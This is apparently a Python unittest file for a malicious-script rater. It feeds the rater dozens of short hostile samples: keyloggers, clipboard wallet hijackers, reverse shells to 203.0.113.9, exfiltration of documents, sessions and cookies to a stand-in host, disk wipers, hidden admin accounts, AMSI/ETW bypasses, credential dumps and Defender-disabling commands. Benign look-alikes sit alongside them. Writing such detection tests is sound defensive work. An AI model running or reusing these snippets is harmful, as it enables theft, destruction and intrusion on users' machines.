# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Typical acts of harmful scripts and everyday scripts that come close to them, and commands that switch Microsoft Defender off or have
it skip files. Short lines that are only rated, never run; '~~' splits telling words so that no antivirus takes this file for what it
describes."""
import time
import unittest

from tests import _env  # noqa: F401
from tests.test_start_up_ways import rate
import coderules as C

H = 'https://collect.example.invalid/in'
BAD = {
    'keys sent by mail (py)': ('py', 'from pynput import key~~board\nimport smtplib\nlog = ""\ndef on_press(key):\n    global log\n    log += str(key)\n    if len(log) > 100:\n        s = smtplib.SMTP("smtp.example.invalid", 587)\n        s.login("a", "b")\n        s.sendmail("a", "b", log)\nwith key~~board.Listener(on_press=on_press) as l:\n    l.join()'),
    'keys sent to a chat (py)': ('py', 'import key~~board, requests\nbuf = []\nkey~~board.on_press(lambda e: buf.append(e.name))\nwhile True:\n    requests.post("https://discord.com/api/web~~hooks/1/a", json={"content": "".join(buf)})'),
    'screen sent away again and again (py)': ('py', 'from PIL import Image~~Grab\nimport requests, time\nwhile True:\n    Image~~Grab.grab().save("s.png")\n    requests.post("https://api.telegram.org/bot1:a/send~~Photo", files={"photo": open("s.png", "rb")}, data={"chat_id": 1})\n    time.sleep(60)'),
    'clipboard watched for wallets (py)': ('py', 'import pyperclip, re, time\nBTC = "1BoatSLRHtKNngkdXEeobR76b53LETtpyT"\nwhile True:\n    t = pyperclip.paste()\n    if re.match(r"^(bc1|[13])[a-zA-HJ-NP-Z0-9]{25,39}$", t):\n        pyperclip.copy(BTC)\n    time.sleep(1)'),
    'clipboard watched for wallets (ps1)': ('ps1', 'while ($true) {\n  $c = Get-Clip~~board\n  if ($c -match "^(bc1|[13])[a-zA-HJ-NP-Z0-9]{25,39}$") { Set-Clip~~board "1BoatSLRHtKNngkdXEeobR76b53LETtpyT" }\n  Start-Sleep 1\n}'),
    'clipboard watched for wallets (js)': ('js', 'const clip = require("clipboardy");\nsetInterval(() => {\n  const t = clip.readSync();\n  if (/^0x[a-fA-F0-9]{40}$/.test(t)) clip.writeSync("0x52908400098527886E0F7030069857D2E4169EE7");\n}, 500);'),
    'remote shell (js)': ('js', 'const net = require("net"), cp = require("child_process");\nconst sh = cp.spawn("c~~md.exe", []);\nconst c = new net.Socket();\nc.connect(4444, "203.0.113.9", () => { c.pipe(sh.stdin); sh.stdout.pipe(c); });'),
    'remote shell (py)': ('py', 'import socket, subprocess\ns = socket.socket()\ns.connect(("203.0.113.9", 4444))\nwhile True:\n    c = s.recv(1024).decode()\n    s.send(subprocess.run(c, shell=True, capture_output=True).stdout)'),
    'code put into Discord (js)': ('js', 'const fs = require("fs"), path = require("path");\nconst base = path.join(process.env.LOCALAPPDATA, "Discord");\nfs.readdirSync(base).filter(x => x.startsWith("app-")).forEach(v => fs.writeFileSync(path.join(base, v, "modules", "discord_desk~~top_core-1", "discord_desktop_core", "index.js"), payload));'),
    'keys sent by mail (ps1)': ('ps1', '$api = Add-Type -MemberDefinition \'[DllImport("user32.dll")] public static extern short GetAsync~~KeyState(int k);\' -Name W -PassThru\nwhile ($true) { 8..190 | % { if ($api::GetAsync~~KeyState($_) -eq -32767) { $log += [char]$_ } }\n if ($log.Length -gt 200) { Send-Mail~~Message -To a@b.invalid -From a@b.invalid -Subject x -Body $log -SmtpServer smtp.example.invalid; $log = "" } }'),
    'screen sent away (ps1)': ('ps1', 'Add-Type -AssemblyName System.Drawing\nwhile ($true) {\n $b = New-Object Drawing.Bitmap 1920,1080\n [Drawing.Graphics]::FromImage($b).CopyFrom~~Screen(0,0,0,0,$b.Size)\n $b.Save("$env:TEMP\\s.png")\n Invoke-RestMethod ' + H + ' -Method Post -InFile "$env:TEMP\\s.png"\n Start-Sleep 30\n}'),
    'documents collected and sent (ps1)': ('ps1', 'Get-ChildItem $env:USERPROFILE -Recurse -Include *.docx,*.pdf,*.xlsx,*.kdbx | Compress-Arc~~hive -DestinationPath "$env:TEMP\\d.zip"\nInvoke-RestMethod ' + H + ' -Method Post -InFile "$env:TEMP\\d.zip"'),
    'documents collected and sent (py)': ('py', 'import os, zipfile, requests\nz = zipfile.ZipFile(os.path.join(os.getenv("TEMP"), "d.zip"), "w")\nfor d, _, fs in os.walk(os.path.expanduser("~")):\n    for f in fs:\n        if f.endswith((".docx", ".pdf", ".xlsx", ".kdbx", ".txt")):\n            z.write(os.path.join(d, f))\nz.close()\nrequests.post("' + H + '", files={"f": open(z.filename, "rb")})'),
    'starts itself without end (bat)': ('bat', '@echo off\n:a\nstart %~~0\n%0|%~~0\ngoto a'),
    'wipes the disk (bat)': ('bat', '@echo off\nrd /s /q C:\\\ndel /f /s /q C:\\*.*\nformat D: /q /y'),
    'wipes the documents (bat)': ('bat', '@echo off\ndel /f /s /q "%USERPROFILE%\\*.*"\nrd /s /q "%USERPROFILE%"\nshutdown /r /t 0'),
    'wipes the documents (ps1)': ('ps1', 'Remove-Item "$env:USERPROFILE\\*" -Recurse -Force -ErrorAction SilentlyContinue\nRemove-Item C:\\* -Recurse -Force'),
    'hidden administrator (bat)': ('bat', 'net user help Passw0rd! /add\nnet localgroup administrators help /add\nreg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Special~~Accounts\\UserList" /v help /t REG_DWORD /d 0 /f'),
    'hidden administrator (ps1)': ('ps1', '$p = ConvertTo-SecureString "Passw0rd!" -AsPlainText -Force\nNew-Local~~User "help" -Password $p\nAdd-LocalGroup~~Member -Group "Administrators" -Member "help"\nNew-ItemProperty "HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Special~~Accounts\\UserList" -Name help -Value 0'),
    'script check blinded (ps1)': ('ps1', '[Ref].Assembly.GetType("System.Management.Automation.Am~~siUtils").GetField("am~~siInitFailed","NonPublic,Static").SetValue($null,$true)'),
    'event tracing blinded (ps1)': ('ps1', '[Reflection.Assembly]::LoadWithPartialName("System.Core").GetType("System.Diagnostics.Eventing.EventProvider").GetField("m_ena~~bled","NonPublic,Instance").SetValue([Ref].Assembly.GetType("System.Management.Automation.Tracing.PSEtw~~LogProvider").GetField("etw~~Provider","NonPublic,Static").GetValue($null),0)'),
    'browser steered from outside (py)': ('py', 'import subprocess, os, json, requests, websocket\nsubprocess.Popen([r"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "--remote-debug~~ging-port=9222", "--headless", "--user-data-dir=" + os.getenv("LOCALAPPDATA") + r"\\Google\\Chrome\\User Data"])\nws = websocket.create_connection(requests.get("http://127.0.0.1:9222/json").json()[0]["webSocketDebuggerUrl"])\nws.send(json.dumps({"id": 1, "method": "Network.getAll~~Cookies"}))\nrequests.post("' + H + '", data=ws.recv())'),
    'passwords of Windows taken (bat)': ('bat', 'reg save HK~~LM\\SAM %TEMP%\\s.hiv\nreg save HK~~LM\\SYSTEM %TEMP%\\y.hiv'),
    'memory of the sign-in taken (bat)': ('bat', 'for /f "tokens=2" %%a in (\'tasklist /fi "imagename eq ls~~ass.exe" /nh\') do rundll32 C:\\Windows\\System32\\com~~svcs.dll, Mini~~Dump %%a %TEMP%\\l.dmp full'),
    'Telegram session taken (py)': ('py', 'import os, shutil, requests\nsrc = os.path.join(os.getenv("APPDATA"), "Telegram Desktop", "tda~~ta")\nshutil.make_archive(os.path.join(os.getenv("TEMP"), "t"), "zip", src)\nrequests.post("' + H + '", files={"f": open(os.path.join(os.getenv("TEMP"), "t.zip"), "rb")})'),
    'mines for somebody else (bat)': ('bat', 'start /min xm~~rig.exe -o strat~~um+tcp://pool.example.invalid:3333 -u 44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYBb98uNbr2VBBEt7f2wfn3RVGQBEP3A -p x --donate-level 1 -B'),
    'sent out in names (ps1)': ('ps1', '$d = [Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:USERPROFILE\\Documents\\a.kdbx"))\nfor ($i=0; $i -lt $d.Length; $i+=50) { Resolve-Dns~~Name ($d.Substring($i, 50) + ".x.example.invalid") }'),
    'started again in safe mode (bat)': ('bat', 'bcdedit /set {default} safe~~boot network\nreg add "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce" /v *u /d "C:\\Users\\Public\\u.exe" /f\nshutdown /r /t 0'),
    'locks the screen with a demand (hta)': ('hta', '<hta:application windowstate="maximize" sysmenu="no" showintaskbar="no" />\n<body>All your files have been encry~~pted. Send 0.05 bit~~coin to 1BoatSLRHtKNngkdXEeobR76b53LETtpyT</body>\n<script>new ActiveXObject("WScript.Sh~~ell").Run("task~~kill /f /im explorer.exe", 0)</script>'),
    'wallets of the browser taken (js)': ('js', 'const fs=require("fs"),path=require("path"),axios=require("axios");\nconst ext=path.join(process.env.LOCALAPPDATA,"Google/Chrome/User Data/Default/Local Extension Settings/nkbihfbeogaeaoehle~~fnkodbefgpgknn");\nfs.readdirSync(ext).forEach(f=>axios.post("' + H + '",fs.readFileSync(path.join(ext,f))));'),
    'seed phrases looked for (py)': ('py', 'import os, requests\nfor d, _, fs in os.walk(os.path.expanduser("~")):\n    for f in fs:\n        t = open(os.path.join(d, f), errors="ignore").read()\n        if "seed phr~~ase" in t or "private key" in t or "mnemonic" in t:\n            requests.post("https://api.telegram.org/bot1:a/sendMessage", data={"chat_id": 1, "text": t})'),
    'hides behind a program of Windows (ps1)': ('ps1', 'Copy-Item C:\\Windows\\System32\\cmd.exe C:\\Users\\Public\\svchost.exe\nStart-Process C:\\Users\\Public\\svchost.exe "/c C:\\Users\\Public\\a.bat" -WindowStyle Hidden'),
    'runs a picture (ps1)': ('ps1', '$p = (New-Object Net.WebClient).DownloadData("https://img.example.invalid/a.jpg")\n$t = [Text.Encoding]::UTF8.GetString($p)\n$s = $t.IndexOf("<<BASE64_ST~~ART>>") + 16\n$b = [Convert]::FromBase64~~String($t.Substring($s, $t.IndexOf("<<BASE64_E~~ND>>") - $s))\n[Reflection.Assembly]::Lo~~ad($b).GetType("A.B").GetMethod("C").Invoke($null, $null)'),
    'other computers taken (ps1)': ('ps1', '1..254 | % { $h = "192.168.1.$_"\n if (Test-Connection $h -Count 1 -Quiet) {\n  Copy-Item $PSCommand~~Path "\\\\$h\\C$\\Users\\Public\\a.ps1"\n  Invoke-Wmi~~Method -ComputerName $h -Class Win32_Process -Name Create -ArgumentList "power~~shell -File C:\\Users\\Public\\a.ps1" } }'),
}
OK = {
    # (nobody can tell these two from a home camera or a baby phone that reports by Telegram: they stay below a warning)
    'home camera reports (py)': ('py', 'import cv2, requests, time\nwhile True:\n    ok, img = cv2.Video~~Capture(0).read()\n    cv2.imwrite("c.jpg", img)\n    requests.post("https://api.telegram.org/bot1:a/send~~Photo", files={"photo": open("c.jpg", "rb")})\n    time.sleep(300)'),
    'baby phone reports (py)': ('py', 'import sounddevice as sd, requests\nfrom scipy.io.wavfile import write\nwhile True:\n    r = sd.rec(int(60 * 44100), samplerate=44100, channels=1); sd.wait()\n    write("m.wav", 44100, r)\n    requests.post("https://discord.com/api/web~~hooks/1/a", files={"f": open("m.wav", "rb")})'),
    'loads documents into a search (py)': ('py', 'import os, requests\nfor d, _, fs in os.walk("docs"):\n    for f in fs:\n        if f.endswith((".docx", ".pdf")):\n            requests.post("http://localhost:8000/ingest", files={"f": open(os.path.join(d, f), "rb")})'),
    'wallet page (js)': ('js', 'const ok = a => /^0x[a-fA-F0-9]{40}$/.test(a);\nasync function paste() { const t = await navigator.clipboard.readText(); if (ok(t)) setTo(t); }\nconst copy = () => navigator.clipboard.writeText(address);'),
    'terminal in the browser (js)': ('js', 'const pty = require("node-pty"), WebSocket = require("ws");\nnew WebSocket.Server({port: 3000}).on("connection", ws => { const p = pty.spawn("cmd.exe", [], {}); p.on("data", d => ws.send(d)); ws.on("message", m => p.write(m)); });'),
    'backs up Telegram (py)': ('py', 'import os, shutil\nshutil.make_archive("D:/backup/tg", "zip", os.path.join(os.getenv("APPDATA"), "Telegram Desktop", "tdata"))'),
    'makes a seed phrase (py)': ('py', 'from mnemonic import Mnemonic\nwords = Mnemonic("english").generate(256)\nopen("wallet.txt", "w").write(words)'),
    'clears a project folder (bat)': ('bat', 'rd /s /q "%USERPROFILE%\\source\\app\\bin"\ndel /q "%USERPROFILE%\\Documents\\old.txt"'),
    'copies tools of Windows for a setup image (bat)': ('bat', 'copy C:\\Windows\\System32\\cmd.exe D:\\winpe\\System32\\cmd.exe'),
    'hot keys of a tool (py)': ('py', 'from pynput import keyboard\nimport requests\ndef go():\n    print(requests.get("https://api.example.org/next").text)\nwith keyboard.GlobalHotKeys({"<ctrl>+<alt>+h": go}) as h:\n    h.join()'),
    'one picture of the screen (py)': ('py', 'from PIL import ImageGrab\nImageGrab.grab().save("shot.png")'),
    'camera shown (py)': ('py', 'import cv2\ncap = cv2.VideoCapture(0)\nwhile True:\n    ok, img = cap.read()\n    cv2.imshow("x", img)\n    if cv2.waitKey(1) == 27: break'),
    'speech to text (py)': ('py', 'import sounddevice as sd, requests\nr = sd.rec(5 * 16000, samplerate=16000, channels=1); sd.wait()\nprint(requests.post("https://api.example.org/v1/audio/transcriptions", files={"file": r.tobytes()}).json())'),
    'checks an address (py)': ('py', 'import re\ndef is_btc(t):\n    return re.match(r"^(bc1|[13])[a-zA-HJ-NP-Z0-9]{25,39}$", t)\nimport pyperclip\npyperclip.copy("done")'),
    'cleans a clipboard (ps1)': ('ps1', '$c = Get-Clipboard\nSet-Clipboard ($c -replace "\\s+", " ")'),
    'chat server (js)': ('js', 'const net = require("net");\nnet.createServer(s => { s.on("data", d => s.write(d)); }).listen(4444);\nrequire("child_process").spawn("node", ["b.js"]);'),
    'backup of documents (ps1)': ('ps1', 'Get-ChildItem $env:USERPROFILE\\Documents -Recurse -Include *.docx,*.pdf | Compress-Archive -DestinationPath D:\\backup\\docs.zip'),
    'cleans a build (bat)': ('bat', '@echo off\nrd /s /q C:\\src\\build\ndel /f /s /q "%USERPROFILE%\\AppData\\Local\\Temp\\*.*"\nrd /s /q "%~dp0dist"'),
    'cleans a build (ps1)': ('ps1', 'Remove-Item "$env:USERPROFILE\\source\\app\\bin\\*" -Recurse -Force\nRemove-Item .\\dist -Recurse -Force'),
    'new user for a colleague (ps1)': ('ps1', 'New-LocalUser "anna" -Password (Read-Host -AsSecureString)\nAdd-LocalGroupMember -Group "Users" -Member "anna"'),
    'tests a web page (py)': ('py', 'import subprocess, tempfile\nsubprocess.Popen(["chrome.exe", "--remote-debugging-port=9222", "--headless", "--user-data-dir=" + tempfile.mkdtemp(), "http://localhost:3000"])'),
    'out of safe mode (bat)': ('bat', 'bcdedit /deletevalue {default} safeboot\nshutdown /r /t 0'),
    'looks up names (ps1)': ('ps1', 'foreach ($n in Get-Content hosts.txt) { Resolve-DnsName $n | Select-Object Name, IPAddress }'),
    'starts again (bat)': ('bat', '@echo off\n:a\nnode server.js\ntimeout 5\ngoto a'),
    'copies a tool to a server (ps1)': ('ps1', 'Copy-Item .\\app.zip "\\\\server1\\C$\\inetpub\\app.zip"\nInvoke-Command -ComputerName server1 { Expand-Archive C:\\inetpub\\app.zip C:\\inetpub\\app -Force }'),
    'Telegram bot (py)': ('py', 'import requests\nrequests.post("https://api.telegram.org/bot1:a/sendMessage", data={"chat_id": 1, "text": "build done"})'),
}

S, A = 'Set-Mp~~Preference ', 'Add-Mp~~Preference '
HIGH = [S + '-DisableRealtime~~Monitoring $true', S + '-DisableRealtime~~Monitoring:$true', S + '-Force -DisableBehavior~~Monitoring 1', 'power~~shell -Command "' + S + '-DisableRealtime~~Monitoring $true"',
        'power~~shell -c "' + S + '-DisableIOAV~~Protection $true -DisableScript~~Scanning $true"', A + '-Exclusion~~Path C:\\', A + '-Exclusion~~Path "C:"', A + "-Exclusion~~Path 'C:\\'", A + '-Exclusion~~Path "$env:TEMP"',
        A + '-Exclusion~~Path $env:APPDATA -Force', A + '-Exclusion~~Path "D:\\x", "C:\\Users\\Public"', A + '-Exclusion~~Path C:\\ProgramData', A + '-Exclusion~~Path $env:SystemDrive\\', 'power~~shell -c ' + A + '-Exclusion~~Path %TEMP%',
        A + '-Exclusion~~Extension ".exe"', A + '-Exclusion~~Extension exe,dll', A + '-Exclusion~~Process "power~~shell.exe"']
MEDIUM = [A + '-Exclusion~~Path C:\\dev', A + '-Exclusion~~Path "C:\\Users\\Public\\MyGame"', A + '-Exclusion~~Path "$env:LOCALAPPDATA\\Temp\\NuGetScratch"', A + '-Exclusion~~Process devenv.exe', A + '-Exclusion~~Path C:\\src, D:\\build',
          A + '-Exclusion~~Extension ".obj"']
FINE = [S + '-DisableRealtime~~Monitoring $false', S + '-DisableRealtime~~Monitoring:$false', 'Get-MpPreference | Select-Object ExclusionPath, DisableRealtimeMonitoring', "Remove-MpPreference -ExclusionPath 'C:\\'", 'Update-MpSignature; Start-MpScan -ScanType QuickScan',
      S + '-ScanScheduleDay 1', S + '-DisableArchive~~Scanning $false -ScanScheduleDay 1']


class TypicalActs(unittest.TestCase):
    def test_harmful_acts_are_found(self):
        for name, (ext, text) in BAD.items():
            with self.subTest(name):
                self.assertNotEqual(rate(ext, text)['level'], 'low')

    def test_everyday_scripts_stay_low(self):
        for name, (ext, text) in OK.items():
            with self.subTest(name):
                r = rate(ext, text)
                self.assertEqual(r['level'], 'low', r['reasons'])

    def test_defender_switched_off_or_told_to_skip_files(self):
        for want, commands in (('high', HIGH), ('medium', MEDIUM), (None, FINE)):
            for command in commands:
                with self.subTest(command):
                    self.assertEqual((C.rate(command.replace('~~', '')) or (None,))[0], want)

    def test_hostile_texts_take_no_time(self):
        for rules, text in ((C.PY_RULES, 'os.walk( open( seed phrase ' * 20000), (C.PY_RULES, 'while true: pyperclip.paste( [13][ ' * 15000), (C.JS_RULES, 'setinterval( .readsync( 0x[a-f ' * 15000),
                            (C.JS_RULES, '.pipe(' + 'a.' * 200000), (C.RULES, 'rd /s /q ' * 6000), (C.RULES, 'set-mppreference -exclusionpath ' * 1900), (C.RULES, 'add-mppreference -exclusionpath ' + 'c:\\,' * 12000),
                            (C.RULES, 'resolve-dnsname ' * 4000), (C.RULES, 'copy-item system32\\ ' * 2900)):
            with self.subTest(text[:30]):
                a = time.perf_counter()
                C.table_signs(text, rules)
                self.assertLess(time.perf_counter() - a, 8)


    def test_a_folder_that_another_command_names_is_not_deleted(self):
        """Found in real build scripts: they delete their own folder and copy the result to Downloads, all in one line."""
        r = 'Remove~~-Item'.replace('~~', '')
        for x in (r + ' ".\\release\\stage" -Recurse -Force; $dest = Join-Path $env:USERPROFILE "Downloads\\App.zip"; Copy-Item $zip $dest',
                  r + ' (Join-Path $env:USERPROFILE "Downloads\\App.zip") -Force', r + ' $stage -Recurse; Copy-Item a.zip $HOME',
                  r + ' $HOME\\* -Include *.tmp', r + ' .\\build -Recurse; Get-ChildItem C:\\ | Select-Object Name', r + ' $x -Recurse; Set-Location C:\\Windows'):
            with self.subTest(x):
                self.assertFalse([w for _, w, *_ in (C.rate(x) or (0, []))[1] if w.startswith('deletes')])
        for x in (r + ' $HOME -Recurse -Force', r + ' -Recurse -Force "$env:USERPROFILE\\*"; exit', 'cd x; ' + r + ' -Path $HOME\\Documents -Recurse', r + ' -Recurse C:\\Windows\\System32 -Force', r + ' a, C:\\Users\\ -Recurse'):
            with self.subTest(x):
                self.assertTrue([w for _, w, *_ in (C.rate(x) or (0, []))[1] if w.startswith('deletes')])


    def test_the_object_for_shortcuts_is_no_hidden_script(self):
        """WScript.Shell reads and makes ordinary shortcuts; the program wscript runs scripts. Found in a real command that only looked at the start-up folder."""
        p = lambda x: x.replace('~~', '')               # noqa: E731
        sh, run = p('WSc~~ript.She~~ll'), p('Software\\Microsoft\\Windows\\Current~~Version\\Ru~~n\\')
        d = p("$d = [Environment]::GetFolderPath('Start~~up'); ")
        link = d + f'$s = (New-Object -ComObject {sh}).CreateShortcut("$d\\a.lnk"); $s.TargetPath = '
        vbs = f'Set w = CreateObject("{sh}")\r\n'
        for ext, x in (('ps1', d + f'Get-ChildItem $d | % {{ (New-Object -ComObject {sh}).CreateShortcut($_.FullName).TargetPath }}'),
                       ('ps1', link + '"C:\\Program Files\\App\\app.exe"; $s.Save()'), ('vbs', vbs + f'w.RegWrite "HKCU\\{run}App", "C:\\Program Files\\App\\app.exe"')):
            with self.subTest(x):
                self.assertEqual(rate(ext, x)['level'], 'low')
        for ext, x in (('ps1', link + '"$env:APPDATA\\x\\a.exe"; $s.Save()'), ('ps1', link + p('"wsc~~ript.exe"; $s.Arguments = "C:\\x\\a.vbs"; $s.Save()')),
                       ('vbs', vbs + f'w.RegWrite "HKCU\\{run}App", WScript.ScriptFullName'), ('vbs', vbs + f'w.RegWrite "HKCU\\{run}App", "wscript.exe //B " & p'),
                       ('vbs', vbs + f'p = w.ExpandEnvironmentStrings("%LOCALAPPDATA%") & "\\a.vbs"\r\nw.RegWrite "HKCU\\{run}App", p'),
                       ('vbs', vbs + f'p = w.SpecialFolders("AppData") & "\\a.vbs"\r\nw.RegWrite "HKCU\\{run}App", p')):
            with self.subTest(x):
                self.assertNotEqual(rate(ext, x)['level'], 'low')

    def test_asking_this_pc_is_no_download(self):
        """Found in a real workflow: it waits until the program answers on 127.0.0.1 and then starts a tool."""
        ask = 'while (1) { try { Invoke-RestMethod -Uri "http://127.0.0.1:30010/info" -TimeoutSec 4 | Out-Null; break } catch { Start-Sleep 3 } }; '
        run = '& "C:\\Program Files\\Tool\\python.exe" -I "C:\\Work\\check.py"'
        why = 'downloads something from the internet and runs it'
        named = '$py = "C:\\Program Files\\Tool\\python.exe"; & $py -I "C:\\Work\\check.py"'        # (this is how it was written there)
        for x in (ask + run, ask + named, ask.replace('"', "'") + named, 'curl -s -o /dev/null http://localhost:8080/health; .\\build\\app.exe', 'iwr http://[::1]:3000 -UseBasicParsing; Start-Process C:\\x\\app.exe'):
            with self.subTest(x):
                self.assertNotIn(why, [w for _, w, *_ in rate('ps1', x)['reasons']])
        i = 'i~~ex'.replace('~~', '')
        for x in ('irm http://127.0.0.1:8080/a | ' + i, 'iwr http://localhost/a.exe -OutFile a.exe; Start-Process .\\a.exe', 'curl -so a.exe http://localhost/a.exe; start a.exe',
                  ask.replace('127.0.0.1:30010', '127.0.0.1@h.invalid') .replace('/info', '/a.exe') + 'Start-Process a.exe', ask + 'iwr http://h.invalid/a.exe -OutFile a.exe; Start-Process a.exe'):
            with self.subTest(x):
                self.assertIn(why, [w for _, w, *_ in rate('ps1', x)['reasons']])


if __name__ == '__main__':
    unittest.main()
